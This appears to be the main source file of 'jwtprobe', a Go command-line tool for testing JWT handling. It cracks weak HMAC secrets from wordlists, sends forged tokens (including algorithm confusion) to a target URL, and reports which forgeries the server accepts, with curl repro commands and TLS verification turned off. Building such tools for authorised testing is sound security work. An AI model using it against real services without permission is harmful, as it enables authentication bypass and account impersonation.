package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"
)

const (
	toolName     = "jwtprobe"
	agentePadrao = "jwtprobe"
)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type opcoes struct {
	tokenBruto string
	url        string
	onde       string
	metodo     string
	headers    listaFlag
	wordlists  listaFlag
	chavePub   string
	rate       float64
	timeout    time.Duration
	maxCorpo   int64
}

func uso() {
	fmt.Fprint(os.Stderr, `jwtprobe — o que o token diz, e o que o servidor aceita

USO
  jwtprobe -token <jwt> [-u <url> -onde <lugar>] [-w <wordlist>] [-pub <arquivo>]

SEM -u a ferramenta só LÊ o token (offline): claims, cabeçalho, avisos e, com
-w, a quebra do segredo HMAC. Com -u ela também FORJA e pergunta ao servidor.

OPÇÕES
  -token  o JWT (aceita com ou sem o prefixo "Bearer ")
  -u      URL autenticada onde testar as forjas
  -onde   onde o token vai na requisição (padrão: auth)
            auth            → header "Authorization: Bearer <token>"
            header:X-Token   → nesse cabeçalho, cru
            cookie:sessao    → nesse cookie
            query:token      → nesse parâmetro da URL
  -m      método (padrão GET)             -H  header extra (repetível)
  -w      wordlist de segredos para quebrar o HMAC (repetível)
  -pub    arquivo da chave PÚBLICA, para a confusão RS256→HS256
  -rate   teto de requisições por segundo (0 = sem teto)
  -json   NDJSON em stdout (ver ../EVENTOS.md)

EXEMPLOS
  # só ler o token e tentar o segredo
  jwtprobe -token eyJhbGciOi... -w seclists/Passwords/Common-Credentials/10k-most-common.txt

  # perguntar ao servidor o que ele aceita
  jwtprobe -token eyJhbGciOi... -u https://api.alvo.lab/me -onde auth

  # confusão de algoritmo, com a chave pública que o alvo publica
  jwtprobe -token eyJhbGciOiJSUzI1... -u https://api.alvo.lab/me -pub jwks-pub.pem
`)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.StringVar(&o.tokenBruto, "token", "", "")
	fs.StringVar(&o.url, "u", "", "")
	fs.StringVar(&o.onde, "onde", "auth", "")
	fs.StringVar(&o.metodo, "m", "GET", "")
	fs.Var(&o.headers, "H", "")
	fs.Var(&o.wordlists, "w", "")
	fs.StringVar(&o.chavePub, "pub", "", "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 12*time.Second, "")
	fs.BoolVar(&jsonOut, "json", false, "")
	fs.Int64Var(&o.maxCorpo, "maxcorpo", 512*1024, "")

	if err := fs.Parse(args); err != nil {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: %v\n", toolName, err)
		os.Exit(2)
	}
	if o.tokenBruto == "" {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: falta -token\n", toolName)
		os.Exit(2)
	}
	return o
}

func diga(format string, a ...any) {
	if jsonOut {
		return
	}
	fmt.Printf(format+"\n", a...)
}

func main() {
	o := parse(os.Args[1:])
	inicio := time.Now()
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339)})

	t, err := decodificar(o.tokenBruto)
	if err != nil {
		die(inicio, err)
	}

	diga("cabeçalho: %s", comoJSON(t.Cabecalho))
	diga("payload  : %s", comoJSON(t.Corpo))
	diga("algoritmo: %s", t.alg())
	if exp, ok := t.Corpo["exp"].(float64); ok {
		q := time.Unix(int64(exp), 0)
		estado := "válido"
		if time.Now().After(q) {
			estado = "EXPIRADO"
		}
		diga("expira   : %s (%s)", q.Format(time.RFC3339), estado)
	}
	diga("")

	for _, a := range revisarClaims(t) {
		diga("[%s] %s", strings.ToUpper(a.Sev), a.Titulo)
		diga("      %s\n", a.Detalhe)
		emit("finding", evt{"ftype": a.Ftype, "sev": a.Sev, "title": a.Titulo, "detail": a.Detalhe})
	}

	if len(o.wordlists) > 0 {
		quebrarSegredo(t, o, inicio)
	}

	if o.url == "" {
		diga("sem -u: só a leitura do token. Para saber o que o SERVIDOR aceita, informe uma URL autenticada.")
		fim(inicio, true, "", nil)
		return
	}

	chavePub := ""
	if o.chavePub != "" {
		b, err := os.ReadFile(o.chavePub)
		if err != nil {
			die(inicio, fmt.Errorf("chave pública %s: %v", o.chavePub, err))
		}
		chavePub = string(b)
	}

	ctx, cancelar := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancelar()
	cliente := &http.Client{
		Timeout:       o.timeout,
		Transport:     &http.Transport{Proxy: http.ProxyFromEnvironment, TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	lim := novoLimitador(o.rate)

	bom, ok1 := pedir(ctx, cliente, o, t.Bruto, lim)
	lixo, ok2 := pedir(ctx, cliente, o, "eyJhbGciOiJIUzI1NiJ9.eyJhIjoxfQ.aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", lim)
	if !ok1 || !ok2 {
		die(inicio, fmt.Errorf("não consegui medir o oráculo em %s (o alvo não respondeu)", o.url))
	}
	diga("oráculo  : com token → %d (%d bytes) · com token inválido → %d (%d bytes)",
		bom.status, bom.tam, lixo.status, lixo.tam)
	if bom.igual(lixo) {
		diga("")
		diga("PARANDO: este endpoint responde IGUAL com token válido e com token inválido.")
		diga("Ele não distingue sessão, então nenhuma forja provaria nada aqui.")
		diga("Escolha uma URL que devolva conteúdo autenticado (e que negue sem token).")
		emit("log", evt{"msg": "oráculo inconclusivo: " + o.url + " responde igual com e sem token válido"})
		fim(inicio, true, "", evt{"oraculo": "inconclusivo"})
		return
	}
	diga("")

	achou := 0
	for _, v := range forjar(t, chavePub) {
		if ctx.Err() != nil {
			break
		}
		r, ok := pedir(ctx, cliente, o, v.Token, lim)
		if !ok {
			continue
		}
		if !r.igual(bom) {
			diga("recusado: %-52s → %d (%d bytes)", v.Nome, r.status, r.tam)
			continue
		}
		achou++
		diga("ACEITO   : %s", v.Nome)
		diga("  prova  : %s — resposta %d (%d bytes), idêntica à do token legítimo, "+
			"enquanto um token inválido devolve %d (%d bytes)",
			v.Porque, r.status, r.tam, lixo.status, lixo.tam)
		diga("  token  : %s", v.Token)
		diga("  repetir: curl -s -o /dev/null -w '%%{http_code}' %s %s\n",
			citar(o.url), cabecalhoDeRepro(o, v.Token))
		emit("finding", evt{
			"ftype": v.Ftype, "sev": v.Sev,
			"title":  v.Nome + " aceito em " + o.url,
			"detail": v.Detalhe + " Prova: " + v.Porque + fmt.Sprintf(" (resposta %d/%d bytes, igual à do token legítimo; token inválido devolve %d).", r.status, r.tam, lixo.status),
			"url":    o.url,
			"cmds":   []string{"curl -i " + citar(o.url) + " " + cabecalhoDeRepro(o, v.Token)},
		})
	}

	freadas, _ := lim.resumo()
	if achou == 0 {
		diga("nenhuma forja foi aceita: o servidor verifica a assinatura e o algoritmo.")
		diga("Isso NÃO cobre `jku`/`x5u` (exigem servidor OOB) nem troca de claim com o segredo certo — ver os avisos acima.")
		if freadas > 0 {
			diga("Atenção: o alvo devolveu %d resposta(s) 429/503; resposta freada não vale como recusa.", freadas)
		}
	}
	extra := evt{}
	if freadas > 0 {
		extra["rate_limited"] = freadas
	}
	fim(inicio, ctx.Err() == nil,
		map[bool]string{true: "", false: "interrompido por sinal"}[ctx.Err() == nil], extra)
}

func quebrarSegredo(t *token, o opcoes, inicio time.Time) {
	if !strings.HasPrefix(strings.ToUpper(t.alg()), "HS") {
		diga("-w ignorado: só faz sentido em HS256/384/512, e este token é %s.", t.alg())
		return
	}
	n := 0
	for _, arq := range o.wordlists {
		f, err := os.Open(arq)
		if err != nil {
			fmt.Fprintf(os.Stderr, "%s: wordlist %s: %v\n", toolName, arq, err)
			continue
		}
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 0, 64*1024), 1<<20)
		for sc.Scan() {
			s := strings.TrimRight(sc.Text(), "\r")
			n++
			if !t.confereHMAC(s) {
				continue
			}
			f.Close()
			diga("SEGREDO ENCONTRADO: %q (na %d.ª linha de %s)", s, n, arq)
			diga("  com ele dá para assinar QUALQUER claim: id de usuário, papel, escopo.")
			emit("finding", evt{
				"ftype": "jwt-segredo-fraco", "sev": "crit",
				"title": "segredo HMAC do JWT quebrado por wordlist",
				"detail": fmt.Sprintf("o token %s é assinado com %q, achado em %s. "+
					"Com o segredo, qualquer claim pode ser forjado e a assinatura confere — "+
					"não há nada do lado do servidor que distinga o token forjado do legítimo.",
					t.alg(), s, arq),
				"cmds": []string{toolName + " -token <jwt> -w " + arq},
			})
			return
		}
		f.Close()
	}
	diga("segredo não quebrado em %d candidato(s). Isso NÃO prova que ele é forte: "+
		"prova que não está NESTAS listas.", n)
}

type resposta struct {
	status int
	tam    int
}

func (r resposta) igual(outra resposta) bool {
	if r.status != outra.status {
		return false
	}
	d := r.tam - outra.tam
	if d < 0 {
		d = -d
	}
	margem := outra.tam / 20
	if margem < 32 {
		margem = 32
	}
	return d <= margem
}

func pedir(ctx context.Context, c *http.Client, o opcoes, tk string, lim *limitador) (resposta, bool) {
	alvo := o.url
	req, err := http.NewRequestWithContext(ctx, strings.ToUpper(o.metodo), alvo, nil)
	if err != nil {
		return resposta{}, false
	}
	req.Header.Set("User-Agent", agentePadrao)
	for _, h := range o.headers {
		if k, v, ok := strings.Cut(h, ":"); ok {
			req.Header.Set(strings.TrimSpace(k), strings.TrimSpace(v))
		}
	}
	switch {
	case o.onde == "auth" || o.onde == "":
		req.Header.Set("Authorization", "Bearer "+tk)
	case strings.HasPrefix(o.onde, "header:"):
		req.Header.Set(strings.TrimPrefix(o.onde, "header:"), tk)
	case strings.HasPrefix(o.onde, "cookie:"):
		req.Header.Set("Cookie", strings.TrimPrefix(o.onde, "cookie:")+"="+tk)
	case strings.HasPrefix(o.onde, "query:"):
		q := req.URL.Query()
		q.Set(strings.TrimPrefix(o.onde, "query:"), tk)
		req.URL.RawQuery = q.Encode()
	default:
		req.Header.Set("Authorization", "Bearer "+tk)
	}
	if lim.esperar(ctx) != nil {
		return resposta{}, false
	}
	resp, err := c.Do(req)
	if err != nil {
		return resposta{}, false
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, o.maxCorpo))
	return resposta{status: resp.StatusCode, tam: len(b)}, true
}

func cabecalhoDeRepro(o opcoes, tk string) string {
	switch {
	case strings.HasPrefix(o.onde, "header:"):
		return "-H " + citar(strings.TrimPrefix(o.onde, "header:")+": "+tk)
	case strings.HasPrefix(o.onde, "cookie:"):
		return "-b " + citar(strings.TrimPrefix(o.onde, "cookie:")+"="+tk)
	case strings.HasPrefix(o.onde, "query:"):
		return "# o token vai em " + o.onde
	}
	return "-H " + citar("Authorization: Bearer "+tk)
}

func comoJSON(m map[string]any) string {
	b, err := json.Marshal(m)
	if err != nil {
		return "(não é JSON)"
	}
	return string(b)
}

func citar(s string) string {
	if s == "" || strings.ContainsAny(s, " \t'\"|;&$`()<>*?[]{}") {
		return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
	}
	return s
}

func die(inicio time.Time, err error) {
	fmt.Fprintf(os.Stderr, "%s: %v\n", toolName, err)
	fim(inicio, false, err.Error(), nil)
	os.Exit(1)
}

func fim(inicio time.Time, ok bool, errMsg string, extra evt) {
	e := evt{"ok": ok, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	for k, v := range extra {
		e[k] = v
	}
	if errMsg != "" {
		e["err"] = errMsg
	}
	emit("end", e)
	if jsonW != nil {
		jsonW.Flush()
	}
}
